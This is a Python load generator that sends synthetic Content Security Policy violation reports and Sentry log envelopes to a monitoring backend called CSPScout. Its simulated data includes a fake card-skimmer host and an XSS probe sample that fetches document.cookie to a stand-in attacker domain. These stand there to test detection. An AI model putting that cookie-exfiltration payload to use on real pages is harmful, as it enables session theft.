#!/usr/bin/env python3
"""CSPScout load and demo generator: realistic CSP reports with noise, spikes and new origins.

Stdlib only. Examples:
  python scripts/loadgen/loadgen.py --url http://127.0.0.1:8080 --key <ingest key> --rate 50 --duration 120
  python scripts/loadgen/loadgen.py --url http://127.0.0.1:8080 --key <key> --rate 2000 --duration 30 --threads 16

Sentry logs (#19): --logs N sends Sentry envelopes with N logs each instead of CSP reports
(--project is the project id from the DSN), e.g. 100 logs x 10 requests/s = 1 000 logs/s:
  python scripts/loadgen/loadgen.py --url http://127.0.0.1:8080 --key <key> --project 1 --logs 100 --rate 10 --duration 60

--spoof-ip sets random X-Forwarded-For values. Only useful when talking to the backend directly (tests):
behind Envoy the real peer address is appended and wins.
"""
import argparse
import json
import random
import threading
import time
import urllib.error
import urllib.request

SITES = [("shop.example.com", ["/", "/cart", "/checkout", "/checkout/payment", "/product/42", "/search"]),
         ("www.example.com", ["/", "/about", "/blog/csp-rollout", "/contact"]),
         ("app.example.com", ["/login", "/dashboard", "/settings/profile", "/reports"])]
UAS = [
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", 30),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36", 12),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0", 12),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15", 10),
    ("Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1", 14),
    ("Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36", 14),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0", 8),
]
LANGS = ["de-CH,de;q=0.9,en;q=0.8", "de-DE,de;q=0.9", "fr-CH,fr;q=0.9", "en-US,en;q=0.9", "it-CH,it;q=0.8"]
# (directive, blocked, source, weight, sample)
VIOLATIONS = [
    ("script-src-elem", "https://www.googletagmanager.com/gtag/js?id=G-XYZ", "", 18, None),
    ("script-src-elem", "https://connect.facebook.net/en_US/fbevents.js", "", 8, None),
    ("img-src", "https://www.google-analytics.com/collect", "", 10, None),
    ("connect-src", "https://api.segment.io/v1/t", "https://cdn.segment.com/analytics.js", 6, None),
    ("style-src-elem", "https://fonts.googleapis.com/css2?family=Roboto", "", 9, None),
    ("font-src", "https://fonts.gstatic.com/s/roboto/v30/x.woff2", "", 7, None),
    ("script-src-elem", "inline", "/static/app.js", 9, "window.dataLayer=window.dataLayer||[];func"),
    ("script-src", "eval", "/static/vendor/legacy-widget.js", 4, None),
    ("style-src-attr", "inline", "", 6, "color: red; display: none"),
    ("frame-src", "https://www.youtube.com/embed/abc", "", 3, None),
    ("img-src", "data", "", 2, None),
    ("script-src-elem", "chrome-extension://aapbdbdomjkkjkaonfhkkikfgjllcleb/content.js", "", 7, None),
    ("script-src-elem", "moz-extension://4f1c2a9e-1111-2222-3333-444455556666/inject.js", "", 3, None),
    ("connect-src", "wss://realtime.example.net/socket", "/static/app.js", 2, None),
]
# Rare but important: a card skimmer appears on checkout pages.
SKIMMER = ("connect-src", "https://cdn-analytics-stats.xyz/c.php", "https://cdn-analytics-stats.xyz/loader.js")
# A probed search field. Browsers cut the sample to 40 characters.
XSS_PROBE = ("script-src-elem", "inline", "", "fetch('//xss-probe.top/c?d='+document.cookie)"[:40])
# Query of the page URL: most visits carry no campaign.
CAMPAIGNS = ["", "", "", "utm_source=newsletter&utm_medium=email&utm_campaign=winter-sale&",
             "utm_source=google&utm_medium=cpc&utm_campaign=brand&utm_term=csp+scout&"]
NEW_ORIGINS = ["https://cdn.jsdelivr.net/npm/x@1/dist/x.min.js", "https://unpkg.com/lib@2/lib.js",
               "https://static.hotjar.com/c/hotjar-1.js", "https://js.stripe.com/v3/"]


def pick(items, weight_index):
    return random.choices(items, weights=[i[weight_index] for i in items])[0]


def report(args):
    host, paths = random.choice(SITES)
    path = random.choice(paths)
    doc = f"https://{host}{path}?{random.choice(CAMPAIGNS)}session=s3cret{random.randint(1, 9999)}"
    if args.skimmer and path.startswith("/checkout") and random.random() < 0.15:
        directive, blocked, source, sample = *SKIMMER, None
    elif args.xss and path == "/search" and random.random() < 0.15:
        directive, blocked, source, sample = XSS_PROBE
    elif random.random() < args.new_origin_rate:
        directive, blocked, source, sample = "script-src-elem", random.choice(NEW_ORIGINS), "", None
    else:
        directive, blocked, source, _, sample = pick(VIOLATIONS, 3)
    enforce = host != "app.example.com"  # app runs Report-Only during the rollout
    body = {
        "document-uri": doc, "referrer": "", "violated-directive": directive, "effective-directive": directive,
        "original-policy": "default-src 'self'; script-src 'self' 'nonce-abc'; style-src 'self'; img-src 'self'; "
                           "connect-src 'self'; frame-src 'none'; report-uri /r/x",
        "disposition": "enforce" if enforce else "report", "blocked-uri": blocked, "status-code": 200,
    }
    if source:
        body.update({"source-file": source, "line-number": random.randint(1, 400), "column-number": random.randint(1, 80)})
    if sample:
        body["script-sample"] = sample
    return host, body


LOG_LEVELS = [("info", 9, 60), ("debug", 5, 20), ("warn", 13, 12), ("error", 17, 6), ("trace", 1, 1), ("fatal", 21, 1)]
LOG_MESSAGES = [("Cart loaded with %s items", "cart"), ("Payment retry %s", "payment"), ("Search took %s ms", "search"),
                ("User signed in after %s attempts", "auth"), ("Image %s failed to load", "media")]


def log_envelope(args):
    """A Sentry `log` envelope item as the browser SDK sends it, with args.logs logs of one trace."""
    trace = "%032x" % random.getrandbits(128)
    now = time.time()
    items = []
    for i in range(args.logs):
        level, severity, _ = pick(LOG_LEVELS, 2)
        template, area = random.choice(LOG_MESSAGES)
        n = random.randint(1, 500)
        items.append({"timestamp": now + i / 1000, "level": level, "severity_number": severity, "trace_id": trace,
                      "body": template % n, "attributes": {
                          "sentry.message.template": {"value": template, "type": "string"},
                          "sentry.message.parameter.0": {"value": n, "type": "integer"},
                          "sentry.release": {"value": random.choice(["1.4.2", "1.5.0"]), "type": "string"},
                          "sentry.environment": {"value": "prod", "type": "string"},
                          "area": {"value": area, "type": "string"},
                          "user.id": {"value": f"u-{random.randint(1, 5000)}", "type": "string"},
                          "page.url": {"value": f"https://shop.example.com/{area}?session=s3cret", "type": "string"}}})
    payload = json.dumps({"version": 2, "items": items})
    item = json.dumps({"type": "log", "item_count": len(items), "content_type": "application/vnd.sentry.items.log+json"})
    return f'{{"sdk":{{"name":"sentry.javascript.browser","version":"11.27.0"}}}}\n{item}\n{payload}\n'.encode()


def worker(args, deadline, per_thread_rate, stats, lock):
    interval = 1.0 / per_thread_rate if per_thread_rate else 0
    nxt = time.perf_counter()
    while time.perf_counter() < deadline:
        spike = 1
        if args.spike and int(time.time()) % 60 < 6:  # 6 s burst every minute
            spike = args.spike
        batch = []
        for _ in range(spike):
            host, body = report(args)
            batch.append(body)
        ua = pick(UAS, 1)[0]
        env = random.choices(["prod", "staging"], weights=[9, 1])[0]
        url = f"{args.url}/r/{args.key}?env={env}&release={random.choice(['1.4.2', '1.4.2', '1.5.0'])}&team=web"
        use_api = random.random() < 0.35
        if use_api:
            payload = [{"type": "csp-violation", "age": random.randint(0, 5000), "url": b["document-uri"], "user_agent": ua,
                        "body": {"documentURL": b["document-uri"], "effectiveDirective": b["effective-directive"],
                                 "blockedURL": b["blocked-uri"], "disposition": b["disposition"], "statusCode": 200,
                                 "originalPolicy": b["original-policy"], "sourceFile": b.get("source-file"),
                                 "lineNumber": b.get("line-number"), "columnNumber": b.get("column-number"),
                                 "sample": b.get("script-sample", "")}} for b in batch]
            data, ctype = json.dumps(payload).encode(), "application/reports+json"
        else:
            data, ctype = json.dumps({"csp-report": batch[0]}).encode(), "application/csp-report"
        headers = {"Content-Type": ctype, "User-Agent": ua, "Accept-Language": random.choice(LANGS)}
        if args.logs:
            url = f"{args.url}/api/{args.project}/envelope/?sentry_key={args.key}"
            data, headers = log_envelope(args), {"Content-Type": "text/plain;charset=UTF-8", "User-Agent": ua}
            batch, use_api = [None] * args.logs, True
        if args.spoof_ip:
            headers["X-Forwarded-For"] = f"203.0.113.{random.randint(1, 254)}, 198.51.100.{random.randint(1, 254)}"
        req = urllib.request.Request(url, data=data, headers=headers, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=10) as r:
                code = r.status
        except urllib.error.HTTPError as e:
            code = e.code
        except OSError:
            code = 0
        with lock:
            stats[code] = stats.get(code, 0) + 1
            stats["reports"] = stats.get("reports", 0) + (len(batch) if use_api else 1)
        if interval:
            nxt += interval
            time.sleep(max(0.0, nxt - time.perf_counter()))


def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--url", default="http://127.0.0.1:8080")
    p.add_argument("--key", required=True)
    p.add_argument("--rate", type=float, default=20, help="requests per second in total (0 = as fast as possible)")
    p.add_argument("--duration", type=float, default=60)
    p.add_argument("--threads", type=int, default=4)
    p.add_argument("--spike", type=int, default=0, help="reports per request during a 6 s burst each minute")
    p.add_argument("--xss", action="store_true", help="inject an XSS probe on the search page")
    p.add_argument("--skimmer", action="store_true", help="inject a card skimmer on checkout pages")
    p.add_argument("--new-origin-rate", type=float, default=0.01)
    p.add_argument("--spoof-ip", action="store_true")
    p.add_argument("--logs", type=int, default=0, help="send Sentry envelopes with this many logs each (needs --project)")
    p.add_argument("--project", type=int, help="project id of the key, for --logs")
    args = p.parse_args()
    if args.logs and not args.project:
        p.error("--logs needs --project")
    args.url = args.url.rstrip("/")
    stats, lock = {}, threading.Lock()
    deadline = time.perf_counter() + args.duration
    threads = [threading.Thread(target=worker, args=(args, deadline, args.rate / args.threads, stats, lock), daemon=True)
               for _ in range(args.threads)]
    start = time.perf_counter()
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    took = time.perf_counter() - start
    requests = sum(v for k, v in stats.items() if isinstance(k, int))
    print(json.dumps({"seconds": round(took, 1), "requests": requests, ("logs" if args.logs else "reports"): stats.get("reports", 0),
                      "req_per_s": round(requests / took, 1), "status": {str(k): v for k, v in stats.items() if isinstance(k, int)}}))


if __name__ == "__main__":
    main()
